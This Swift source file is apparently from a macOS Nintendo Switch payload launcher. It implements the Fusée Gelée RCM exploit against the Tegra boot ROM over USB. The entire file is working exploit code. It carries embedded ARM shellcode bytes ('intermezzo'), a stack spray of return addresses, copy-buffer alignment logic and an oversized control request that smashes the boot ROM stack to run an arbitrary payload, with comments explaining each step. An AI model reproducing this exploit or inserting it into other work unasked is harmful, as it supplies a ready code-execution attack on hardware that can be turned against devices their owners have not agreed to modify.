// Copyright (C) 2018 Mikaela Szekely <qyriad@gmail.com>
// Copyright (C) 2018 Kate Temkin <k@ktemkin.com>
// Copyright (C) 2026 xMikeyzZ
// SPDX-License-Identifier: GPL-2.0-only
//
// Based on Fusée Launcher and rewritten in Swift for macOS in December 2026, following CrystalRCM.
// See THIRD-PARTY-NOTICES.md.

import Foundation
import IOKit
import IOKit.usb
import IOKit.usb.IOUSBLib

/// The small USB transport used by a Switch while it is in Tegra RCM.
///
/// Built on IOKit's C plugin API (`IOCreatePlugInInterfaceForService` →
/// `IOUSBDeviceInterface` / `IOUSBInterfaceInterface`), not the newer
/// IOUSBHost Objective-C framework. The framework opens an interface
/// without calling `SetConfiguration` on the parent device, which left
/// the Tegra bulk endpoints unusable (bulk IN failed with
/// `kIOReturnIOError`). The C plugin API lets us open the device
/// ourselves, set its one configuration, then open and claim the
/// interface, which is what every working RCM tool (fusee-launcher,
/// CrystalRCM) does.
public enum RCM {
    private static let vendor = 0x0955
    private static let product = 0x7321
    private static let payloadAddress: UInt32 = 0x40010000
    private static let payloadStart: UInt32 = 0x40010E40
    private static let stackSprayStart: UInt32 = 0x40014E40
    private static let stackSprayEnd: UInt32 = 0x40017000
    private static let stackEnd: UInt32 = 0x40010000
    private static let highBuffer: UInt32 = 0x40009000
    private static let maximum = 0x30298

    private typealias DevicePtr = UnsafeMutablePointer<UnsafeMutablePointer<IOUSBDeviceInterface500>?>
    private typealias InterfacePtr = UnsafeMutablePointer<UnsafeMutablePointer<IOUSBInterfaceInterface500>?>

    // The IOKit UUID macros expand to `CFUUIDGetConstantUUIDWithBytes`,
    // which Swift's importer rejects, so we build the same UUIDs at
    // runtime. Byte sequences lifted verbatim from IOKit's IOCFPlugIn.h
    // and usb/IOUSBLib.h.
    private static let plugInInterfaceID: CFUUID = CFUUIDCreateWithBytes(nil,
        0xC2, 0x44, 0xE8, 0x58, 0x10, 0x9C, 0x11, 0xD4,
        0x91, 0xD4, 0x00, 0x50, 0xE4, 0xC6, 0x42, 0x6F)
    private static let deviceUserClientTypeID: CFUUID = CFUUIDCreateWithBytes(nil,
        0x9D, 0xC7, 0xB7, 0x80, 0x9E, 0xC0, 0x11, 0xD4,
        0xA5, 0x4F, 0x00, 0x0A, 0x27, 0x05, 0x28, 0x61)
    private static let interfaceUserClientTypeID: CFUUID = CFUUIDCreateWithBytes(nil,
        0x2D, 0x97, 0x86, 0xC6, 0x9E, 0xF3, 0x11, 0xD4,
        0xAD, 0x51, 0x00, 0x0A, 0x27, 0x05, 0x28, 0x61)
    private static let deviceInterfaceID500: CFUUID = CFUUIDCreateWithBytes(nil,
        0xA3, 0x3C, 0xF0, 0x47, 0x4B, 0x5B, 0x48, 0xE2,
        0xB5, 0x7D, 0x02, 0x07, 0xFC, 0xEA, 0xE1, 0x3B)
    private static let interfaceInterfaceID500: CFUUID = CFUUIDCreateWithBytes(nil,
        0x6C, 0x0D, 0x38, 0xC3, 0xB0, 0x93, 0x4E, 0xA7,
        0x80, 0x9B, 0x09, 0xFB, 0x5D, 0xDD, 0xAC, 0x16)

    public static var connected: Bool {
        let s = deviceService()
        guard s != 0 else { return false }
        IOObjectRelease(s)
        return true
    }

    /// Sends one payload and asks the boot ROM to execute it.
    public static func send(_ payload: Data, progress: (Int, Int) -> Void = { _, _ in }) throws {
        guard payload.count <= maximum else { throw AppError.failed("Payload is too large for RCM.") }
        let s = deviceService()
        guard s != 0 else { throw AppError.failed("No Switch in RCM found. Connect it while holding volume +.") }
        defer { IOObjectRelease(s) }

        let device = try openDevice(s)
        defer {
            _ = device.pointee?.pointee.USBDeviceClose(device)
            _ = device.pointee?.pointee.Release(device)
        }

        // IOUSBHost skipped this; without it the bulk endpoints never work.
        try configure(device)

        let intf = try openInterface(on: device)
        defer {
            _ = intf.pointee?.pointee.USBInterfaceClose(intf)
            _ = intf.pointee?.pointee.Release(intf)
        }

        // Pipe 1 is the 16-byte device-ID handshake read (bulk IN).
        var deviceID = [UInt8](repeating: 0, count: 16)
        var received: UInt32 = UInt32(deviceID.count)
        let krRead = deviceID.withUnsafeMutableBufferPointer { buf -> IOReturn in
            intf.pointee!.pointee.ReadPipeTO(intf, 1, buf.baseAddress, &received, 1000, 1000)
        }
        guard krRead == kIOReturnSuccess else {
            throw AppError.failed(iokit("Could not read the RCM handshake", krRead))
        }

        // The boot ROM eats the first 680 bytes of the transfer (4-byte
        // length header + zero padding) as an in-protocol header and
        // does not copy them to IRAM. Memory writes start at offset 680
        // with the intermezzo landing at RCM_PAYLOAD_ADDR itself, so the
        // padding to PAYLOAD_START_ADDR is computed from the intermezzo
        // length alone, not from the whole buffer so far.
        let intermezzo = Data(intermezzoBytes)
        var transfer = Data()
        transfer.append(contentsOf: withUnsafeBytes(of: UInt32(maximum).littleEndian, Array.init))
        transfer.append(Data(repeating: 0, count: 680 - transfer.count))
        transfer.append(intermezzo)
        transfer.append(Data(repeating: 0, count: Int(payloadStart - payloadAddress) - intermezzo.count))
        let first = Int(stackSprayStart - payloadStart)
        transfer.append(payload.prefix(first))
        transfer.append(contentsOf: repeatBytes(payloadAddress, count: Int((stackSprayEnd - stackSprayStart) / 4)))
        transfer.append(payload.dropFirst(first))
        // Always pad to a 0x1000 boundary with at least one byte, as
        // switcheroo and CrystalRCM do: if already aligned, this adds a
        // whole chunk of zeros. The exploit relies on the exact number
        // of 0x1000-byte chunks for the boot ROM's copy-buffer parity.
        transfer.append(Data(repeating: 0, count: 0x1000 - (transfer.count % 0x1000)))

        var chunks = 0
        for offset in stride(from: 0, to: transfer.count, by: 0x1000) {
            let end = min(offset + 0x1000, transfer.count)
            var chunk = [UInt8](transfer[offset..<end])
            let size = UInt32(chunk.count)
            let krWrite = chunk.withUnsafeMutableBufferPointer { buf -> IOReturn in
                intf.pointee!.pointee.WritePipeTO(intf, 2, buf.baseAddress, size, 1000, 1000)
            }
            guard krWrite == kIOReturnSuccess else {
                throw AppError.failed(iokit("Sending the RCM payload failed at chunk \(chunks)", krWrite))
            }
            progress(min(payload.count, offset), payload.count)
            chunks += 1
        }

        // Each 0x1000-byte chunk toggles the boot ROM's copy buffer; the
        // first chunk lands in the high buffer. If chunks is even we're
        // on the low one, so send one more zero chunk to flip back to
        // high. The trigger then has a fixed wLength of 0x7000.
        if chunks.isMultiple(of: 2) {
            var zeros = [UInt8](repeating: 0, count: 0x1000)
            let krPad = zeros.withUnsafeMutableBufferPointer { buf -> IOReturn in
                intf.pointee!.pointee.WritePipeTO(intf, 2, buf.baseAddress, 0x1000, 1000, 1000)
            }
            guard krPad == kIOReturnSuccess else {
                throw AppError.failed(iokit("Could not align to the high copy buffer", krPad))
            }
        }
        let length = Int(stackEnd - highBuffer)
        var response = [UInt8](repeating: 0, count: length)
        let krTrigger: IOReturn = response.withUnsafeMutableBufferPointer { buf in
            var request = IOUSBDevRequestTO(
                bmRequestType: 0x82,
                bRequest: 0x00,
                wValue: 0,
                wIndex: 0,
                wLength: UInt16(length),
                pData: UnsafeMutableRawPointer(buf.baseAddress),
                wLenDone: 0,
                noDataTimeout: 1000,
                completionTimeout: 1000
            )
            return device.pointee!.pointee.DeviceRequestTO(device, &request)
        }
        // A clean return means the device answered normally — the stack smash didn't happen.
        if krTrigger == kIOReturnSuccess {
            throw AppError.failed("The RCM exploit was not accepted by the Switch.")
        }
        progress(payload.count, payload.count)
    }

    private static func openDevice(_ service: io_service_t) throws -> DevicePtr {
        var plugin: UnsafeMutablePointer<UnsafeMutablePointer<IOCFPlugInInterface>?>?
        var score: Int32 = 0
        let krPlugin = IOCreatePlugInInterfaceForService(service,
                                                        Self.deviceUserClientTypeID,
                                                        Self.plugInInterfaceID,
                                                        &plugin, &score)
        guard krPlugin == KERN_SUCCESS, let p = plugin else {
            throw AppError.failed(iokit("Could not create the RCM USB device plugin", IOReturn(krPlugin)))
        }
        defer { _ = p.pointee?.pointee.Release(p) }

        var raw: LPVOID?
        let krQuery = p.pointee!.pointee.QueryInterface(p,
                                                       CFUUIDGetUUIDBytes(Self.deviceInterfaceID500),
                                                       &raw)
        guard krQuery == S_OK, let got = raw else {
            throw AppError.failed(iokit("Could not get the RCM USB device interface", IOReturn(krQuery)))
        }
        let device = got.assumingMemoryBound(to: UnsafeMutablePointer<IOUSBDeviceInterface500>?.self)

        let krOpen = device.pointee!.pointee.USBDeviceOpen(device)
        if krOpen != kIOReturnSuccess && krOpen != kIOReturnExclusiveAccess {
            _ = device.pointee?.pointee.Release(device)
            throw AppError.failed(iokit("Could not open the RCM USB device", krOpen))
        }
        return device
    }

    private static func configure(_ device: DevicePtr) throws {
        var desc: IOUSBConfigurationDescriptorPtr?
        let krDesc = device.pointee!.pointee.GetConfigurationDescriptorPtr(device, 0, &desc)
        guard krDesc == kIOReturnSuccess, let cd = desc else {
            throw AppError.failed(iokit("Could not read the RCM USB configuration", krDesc))
        }
        let krSet = device.pointee!.pointee.SetConfiguration(device, cd.pointee.bConfigurationValue)
        if krSet != kIOReturnSuccess && krSet != kIOReturnBusy {
            throw AppError.failed(iokit("Could not set the RCM USB configuration", krSet))
        }
    }

    private static func openInterface(on device: DevicePtr) throws -> InterfacePtr {
        let any = UInt16(0xFFFF)
        var request = IOUSBFindInterfaceRequest(bInterfaceClass: any,
                                                bInterfaceSubClass: any,
                                                bInterfaceProtocol: any,
                                                bAlternateSetting: any)
        var iterator: io_iterator_t = 0
        let krIter = device.pointee!.pointee.CreateInterfaceIterator(device, &request, &iterator)
        guard krIter == kIOReturnSuccess else {
            throw AppError.failed(iokit("Could not list the RCM USB interfaces", krIter))
        }
        defer { IOObjectRelease(iterator) }

        let svc = IOIteratorNext(iterator)
        guard svc != 0 else { throw AppError.failed("The RCM device has no USB interface.") }
        defer { IOObjectRelease(svc) }

        var plugin: UnsafeMutablePointer<UnsafeMutablePointer<IOCFPlugInInterface>?>?
        var score: Int32 = 0
        let krPlugin = IOCreatePlugInInterfaceForService(svc,
                                                        Self.interfaceUserClientTypeID,
                                                        Self.plugInInterfaceID,
                                                        &plugin, &score)
        guard krPlugin == KERN_SUCCESS, let p = plugin else {
            throw AppError.failed(iokit("Could not create the RCM USB interface plugin", IOReturn(krPlugin)))
        }
        defer { _ = p.pointee?.pointee.Release(p) }

        var raw: LPVOID?
        let krQuery = p.pointee!.pointee.QueryInterface(p,
                                                       CFUUIDGetUUIDBytes(Self.interfaceInterfaceID500),
                                                       &raw)
        guard krQuery == S_OK, let got = raw else {
            throw AppError.failed(iokit("Could not get the RCM USB interface", IOReturn(krQuery)))
        }
        let intf = got.assumingMemoryBound(to: UnsafeMutablePointer<IOUSBInterfaceInterface500>?.self)

        let krOpen = intf.pointee!.pointee.USBInterfaceOpen(intf)
        if krOpen != kIOReturnSuccess && krOpen != kIOReturnExclusiveAccess {
            _ = intf.pointee?.pointee.Release(intf)
            throw AppError.failed(iokit("Could not open the RCM USB interface", krOpen))
        }
        return intf
    }

    /// Walks up from an `IOUSBHostInterface` with matching VID/PID to its
    /// `IOUSBHostDevice` parent. We match on the interface because the
    /// `idVendor`/`idProduct` properties live on the parent on modern
    /// macOS and `IORegistryEntrySearchCFProperty` can find them from
    /// the child, matching the detection path `Console` already uses.
    private static func deviceService() -> io_service_t {
        var iter: io_iterator_t = 0
        guard IOServiceGetMatchingServices(kIOMainPortDefault,
                                           IOServiceMatching("IOUSBHostInterface"),
                                           &iter) == KERN_SUCCESS else { return 0 }
        defer { IOObjectRelease(iter) }
        while true {
            let s = IOIteratorNext(iter)
            guard s != 0 else { break }
            func number(_ key: String) -> Int {
                (IORegistryEntrySearchCFProperty(s, kIOServicePlane, key as CFString, kCFAllocatorDefault,
                                                 IOOptionBits(kIORegistryIterateParents)) as? NSNumber)?.intValue ?? 0
            }
            if number("idVendor") != vendor || number("idProduct") != product {
                IOObjectRelease(s)
                continue
            }
            var current: io_registry_entry_t = s
            while current != 0 {
                if IOObjectConformsTo(current, "IOUSBHostDevice") != 0 { return current }
                var parent: io_registry_entry_t = 0
                let kr = IORegistryEntryGetParentEntry(current, kIOServicePlane, &parent)
                IOObjectRelease(current)
                if kr != KERN_SUCCESS { return 0 }
                current = parent
            }
        }
        return 0
    }

    private static func iokit(_ what: String, _ kr: IOReturn) -> String {
        let hex = String(UInt32(bitPattern: Int32(kr)), radix: 16)
        return "\(what) (0x\(hex))."
    }

    private static func repeatBytes(_ value: UInt32, count: Int) -> Data {
        var result = Data(capacity: count * 4)
        for _ in 0..<count { result.append(contentsOf: withUnsafeBytes(of: value.littleEndian, Array.init)) }
        return result
    }

    private static let intermezzoBytes: [UInt8] = [
        92, 0, 159, 229, 92, 16, 159, 229, 92, 32, 159, 229, 1, 32, 66, 224,
        14, 0, 0, 235, 72, 0, 159, 229, 16, 255, 47, 225, 0, 0, 160, 225,
        72, 0, 159, 229, 72, 16, 159, 229, 1, 41, 160, 227, 7, 0, 0, 235,
        56, 0, 159, 229, 1, 25, 160, 227, 1, 0, 128, 224, 52, 16, 159, 229,
        3, 40, 160, 227, 1, 0, 0, 235, 32, 0, 159, 229, 16, 255, 47, 225,
        4, 48, 145, 228, 4, 48, 128, 228, 4, 32, 82, 226, 251, 255, 255, 26,
        30, 255, 47, 225, 0, 240, 0, 64, 32, 0, 1, 64, 124, 0, 1, 64,
        0, 0, 1, 64, 64, 14, 1, 64, 0, 112, 1, 64
    ]
}
